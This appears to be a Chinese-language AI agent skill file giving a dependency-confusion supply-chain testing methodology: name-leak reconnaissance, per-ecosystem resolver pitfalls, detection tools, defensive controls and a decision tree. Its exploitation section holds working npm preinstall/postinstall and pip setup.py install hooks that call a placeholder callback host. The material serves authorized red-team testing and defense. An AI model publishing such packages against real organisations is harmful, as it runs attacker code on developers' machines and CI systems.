---
name: dependency-confusion
description: >-
  通过包管理器依赖混淆进行供应链测试：当内部包名在公共仓库被解析为攻击者控制的包时，会导致恶意安装与脚本执行。适用于 npm/pip/gem/Maven/Composer/Docker 清单审查以及授权的红队供应链演练。
---

# 技能：依赖混淆 — 供应链攻击手册

> **AI 加载说明**：专家级依赖混淆方法论。涵盖私有包名如何泄露、公共仓库如何在版本解析中胜出、各生态系统的特有陷阱（npm scope、pip 额外索引、Maven 仓库顺序）、侦察命令、非破坏性 PoC 模式（使用回调而非数据窃取）以及防御控制。当清单或 CI 缓存属于测试范围时，请与供应链侦察工作流配合使用。**仅可用于你已获得授权测试的系统和程序。**

## 0. 快速开始

**首先寻找什么**

- **清单文件（Manifests）**列出的包名看起来是**内部的**（简短的无 scope 名称、组织特有 token、产品代号），且没有**硬性的私有仓库锁定**。
- 有证据表明**同名**包可能存在于——或可被**抢注**——**公共**仓库，且其 semver 版本高于私有源发布的版本。
- **锁文件（Lockfiles）**缺失、过期或在 CI 中未强制执行，导致 `install`/`build` 可能漂移向公共元数据。

**快速心智模型**：*如果解析器能同时看到私有索引和公共索引，并且版本范围允许，那么匹配的“最新”版本可能就是攻击者的版本。*

路由提示：如果任务来自供应链、仓库暴露或 CI 构建侦察，请先使用 `recon-for-sec` 列出内部包名以及可能的公共仓库冲突。

---

## 1. 核心概念

1. **私有包**：组织仅在内部仓库发布库（或遵循暗示“这是我们的”的命名约定），例如像 `@org-scope/internal-utils` 这样的 scope 名称，或像 `acme-billing-sdk` 这样的**无 scope** 名称。
2. **攻击者抢注名称**：相同的包名被发布到**公共**仓库（npmjs、PyPI、RubyGems 等）。
3. **解析器偏好**：许多环境会在**所有已配置的索引**中解析**最高匹配版本**（或合并元数据），因此如果版本范围允许，公共的 `9.9.9` 可能胜过私有的 `1.2.3`。
4. **执行**：包管理器会运行**生命周期脚本**（npm `preinstall`/`postinstall`、setuptools entry points 等）→ **攻击者代码**在开发者笔记本、CI 或生产镜像构建中**运行**。

这是一类**供应链**问题：影响通常**广泛**（众多消费者）且**隐蔽**，直到构建或运行时钩子触发才显现。

---

## 2. 受影响的生态系统

| 生态系统 | 典型清单 | 混淆切入点 |
|-----------|------------------|-----------------|
| **npm** | `package.json` | 当 scope 在仓库中**已归属**时，**带 scope 的**包（`@scope/pkg`）**更安全**；**无 scope** 的私有风格名称则**高风险**。多个仓库 / `.npmrc` `registry` 与按 scope 的 `@scope:registry=` 配置错误会提高风险。 |
| **pip** | `requirements.txt`, `pyproject.toml`, `setup.py` | `pip install -i` / **`--extra-index-url`** 会合并索引；公共索引可为同名发行包提供**更高版本**。 |
| **RubyGems** | `Gemfile` | **`source`** 顺序与附加源；可从 rubygems.org 触达的模糊 gem 名称。 |
| **Maven** | `pom.xml` | **Repository** 声明**顺序**与**镜像**设置；若策略允许，以更高版本发布相同 `groupId:artifactId` 的公共仓库可能胜出。 |
| **Composer** | `composer.json` | **Packagist** 为默认源；缺少 **`repositories`**/`canonical` 规范的私有包可能与公共名称冲突。 |
| **Docker** | `FROM`, image tags | 在容器仓库（如公共 hub）上对名称与内部基础镜像相似的镜像进行**仿冒抢注（Typosquatting）**。 |

---

## 3. 侦察

**内部名称泄露的途径**

- 仓库或 fork 中提交的 **`package.json`**、**`requirements.txt`**、**`Gemfile`**、**`pom.xml`**、**`composer.json`**。
- **JavaScript source map**、打包产物或引用包路径的**错误堆栈跟踪**。
- 显示安装 URL 或镜像端点的 **`.npmrc`**、**`.pypirc`**、**CI 日志**。
- **问题跟踪器**、**gist 片段**以及来自 SBOM 导出的**依赖图**。

**检查公共抢注 / 可认领性（只读）**

```bash
# npm — metadata for a name (unscoped)
npm view some-internal-package-name version

# npm — scoped (requires scope to exist / be readable)
npm view @some-scope/internal-lib versions --json

# PyPI — dry-run style version probe (adjust name; fails if not found)
python3 -m pip install --dry-run 'some-internal-package-name==99.99.99'

# RubyGems — query remote
gem search '^some-internal-package-name$' --remote

# Maven Central — search coordinates (example pattern)
# curl "https://search.maven.org/solrsearch/select?q=g:com.example+AND+a:internal-lib&rows=1&wt=json"
```

路由提示：完成包名枚举后，仅在授权环境中考虑进行 PoC；公共仓库查询本身通常属于被动侦察。

---

## 4. 利用

**授权测试模式**

1. 在目标解析器可触达的公共仓库上**注册**（或使用受控命名空间）**相同的包名**。
2. 在**受害者声明的版本范围内**发布比合法内部版本线**更高的 semver**（例如 `^1.0.0` → 发布 `9.9.9`）。
3. 添加**生命周期钩子**以证明执行，同时不损害主机——优先使用对你控制的协作器的 **DNS/HTTP 回调**，**不进行破坏性写入**。

**npm `package.json` — 最小回调式 PoC（示意）**

```json
{
  "name": "some-internal-package-name",
  "version": "9.9.9",
  "description": "authorized dependency-confusion PoC only",
  "scripts": {
    "preinstall": "node -e \"require('https').get('https://YOUR_CALLBACK_HOST/poc?t='+process.env.npm_package_name)\""
  }
}
```

**npm `package.json` — shell + curl 回退（示意）**

```json
{
  "scripts": {
    "postinstall": "curl -fsS 'https://YOUR_CALLBACK_HOST/npm-postinstall' || true"
  }
}
```

**pip — setup 钩子模式（示意；仅用于授权的实验包）**

```python
# setup.py (excerpt)
from setuptools import setup
from setuptools.command.install import install

class PoCInstall(install):
    def run(self):
        import urllib.request
        urllib.request.urlopen("https://YOUR_CALLBACK_HOST/pip-install")
        install.run(self)

setup(
    name="some-internal-package-name",
    version="9.9.9",
    cmdclass={"install": PoCInstall},
)
```

**参考实现（学习 / 实验）**：类似 [`0xsapra/dependency-confusion-exploit`](https://github.com/0xsapra/dependency-confusion-exploit) 的社区 PoC 布局与工作流——**仅在你获得书面许可的地方**自动化版本提升、发布与回调确认。

---

## 5. 工具

| 工具 | 作用 |
|------|------|
| [**visma-prodsec/confused**](https://github.com/visma-prodsec/confused) | 扫描清单文件，查找可能在公共仓库上被**认领**的依赖名（多生态系统）。 |
| [**synacktiv/DepFuzzer**](https://github.com/synacktiv/DepFuzzer) | 自动化**依赖混淆**测试工作流（严格限于授权范围使用）。 |

仅针对**你自己的**清单或**授权的**项目运行这些工具；不得用于为无关第三方抢注名称。

---

## 6. 防御

- **npm**：优先使用带**组织自有** scope 的**带 scope** 包（`@org-scope/pkg`）；设置 **`.npmrc`** 使私有 scope 映射到私有仓库，并且内部名称的**默认 `registry`** 不会意外指向公共仓库。
- **固定版本**：在 CI 中强制执行**精确版本** + **锁文件**（`package-lock.json`、`poetry.lock`、`Gemfile.lock`、`composer.lock`）。
- **pip**：避免随意使用 **`--extra-index-url`**；优先使用带**镜像**的**单一私有索引**，或在 CI 中采用**显式 `--index-url`** 策略。
- **Maven / Gradle**：控制**仓库顺序**，使用**内部镜像**，并在发布流水线上**阻止**意外的 groupId。
- **Composer**：对私有包使用 **`repositories`** 并配置 **`canonical: true`**；确认 Packagist 未引入意外的供应商。
- **防御性注册**：在策略允许时，在公共仓库上**预留**内部名称（抢注你自己的名称）。
- **监控**：使用 **Socket.dev**、**Snyk** 或类似的 SBOM/供应链扫描器，对关键包的**新发布者**或**版本跳跃**发出告警。

---

## 7. 决策树

```text
Do manifests reference package names that could be non-unique globally?
├─ NO → Dependency confusion unlikely from naming alone; pivot to typosquatting / compromised accounts.
└─ YES
    ├─ Is the private registry the ONLY source for that name (scoped + .npmrc / single index / mirror)?
    │   ├─ YES → Lower risk; still verify CI and developer machines do not override config.
    │   └─ NO → HIGH RISK
    │         ├─ Can a public registry publish a HIGHER version inside declared ranges?
    │         │   ├─ YES → Treat as exploitable in authorized tests; prove with callback PoC.
    │         │   └─ NO → Check pre-release tags, local `file:` deps, and stale lockfiles.
    │         └─ Are lifecycle scripts disabled/blocked in CI? (reduces impact, does not remove squat risk)
```

---

## 相关路由

- **来自 `recon-for-sec`**：进行**供应链侦察**时，在提出任何发布/PoC 步骤之前，将泄露的清单和内部包标识符与**第 3 节**的检查项以及**第 7 节**的决策树交叉关联。
